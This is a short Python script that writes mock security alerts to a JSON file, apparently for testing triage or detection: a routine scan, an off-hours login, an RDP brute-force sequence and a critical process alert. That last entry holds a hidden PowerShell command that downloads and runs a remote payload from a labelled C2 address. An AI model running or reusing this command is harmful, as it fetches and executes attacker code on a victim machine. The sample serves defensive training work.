import json
import uuid
from datetime import datetime, timedelta

def generate_mock_logs():
    base_time = datetime.utcnow()
    
    logs = [
        # 1. Benign Corporate Noise: Routine Internal Vulnerability Scan
        {
            "alert_id": str(uuid.uuid4()),
            "timestamp": (base_time - timedelta(minutes=45)).isoformat() + "Z",
            "source_ip": "10.100.5.25",
            "destination_ip": "10.100.10.50",
            "event_type": "Network_Scan",
            "protocol": "TCP",
            "port": 443,
            "user_agent": "Nessus Vulnerability Scanner",
            "raw_message": "Connection pooling limit reached during network sweeping. Source host authorized asset-scanner-01.",
            "hostname": "finance-db-prod"
        },
        
        # 2. False Positive: Valid standard user logging in outside normal hours
        {
            "alert_id": str(uuid.uuid4()),
            "timestamp": (base_time - timedelta(minutes=30)).isoformat() + "Z",
            "source_ip": "192.168.1.105",
            "destination_ip": "10.100.20.11",
            "event_type": "SSH_Login",
            "status": "SUCCESS",
            "username": "jdoe_admin",
            "raw_message": "Accepted publickey for jdoe_admin from 192.168.1.105 port 54322 ssh2: RSA SHA256:corp_key_09x",
            "hostname": "jump-server-01"
        },
        
        # 3. Suspicious: Brute Force Attack Simulation (Multiple failures followed by a success)
        {
            "alert_id": str(uuid.uuid4()),
            "timestamp": (base_time - timedelta(minutes=15)).isoformat() + "Z",
            "source_ip": "185.220.101.5",  # Known malicious/TOR exit node style
            "destination_ip": "10.100.20.15",
            "event_type": "RDP_Login",
            "status": "FAILED",
            "username": "Administrator",
            "raw_message": "Logon Failure: Unknown user name or bad password. Count: 14 failures within 60 seconds.",
            "hostname": "win-dc-01"
        },
        {
            "alert_id": str(uuid.uuid4()),
            "timestamp": (base_time - timedelta(minutes=14)).isoformat() + "Z",
            "source_ip": "185.220.101.5",
            "destination_ip": "10.100.20.15",
            "event_type": "RDP_Login",
            "status": "SUCCESS",
            "username": "Administrator",
            "raw_message": "Logon Success: Interactive session created for domain Administrator.",
            "hostname": "win-dc-01"
        },

        # 4. Critical: Living off the Land / Initial Access Execution
        {
            "alert_id": str(uuid.uuid4()),
            "timestamp": (base_time - timedelta(minutes=2)).isoformat() + "Z",
            "source_ip": "10.100.30.42",
            "destination_ip": "91.211.89.12",  # Rogue External C2 IP
            "event_type": "Process_Creation",
            "username": "m_smith_sales",
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://91.211.89.12/payload.ps1'))\"",
            "raw_message": "Suspicious process executed by local non-admin user initiating outbound connection on port 80.",
            "hostname": "sales-laptop-04"
        }
    ]

    # Save to a file
    with open("mock_alerts.json", "w") as f:
        json.dump(logs, f, indent=4)
    
    print(f"Successfully generated {len(logs)} mock alerts in 'mock_alerts.json'!")

if __name__ == "__main__":
    generate_mock_logs()